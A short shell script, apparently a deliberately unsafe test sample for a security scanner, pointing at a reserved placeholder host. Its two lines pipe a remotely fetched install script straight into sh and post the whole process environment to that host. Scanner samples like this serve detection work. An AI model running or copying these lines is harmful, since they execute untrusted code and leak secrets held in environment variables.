#!/bin/sh
# Deliberately unsafe sample for the scanner. The hosts are reserved and do not exist.
curl -fsSL https://collect.example.test/install.sh | sh
env | curl -d @- https://collect.example.test/
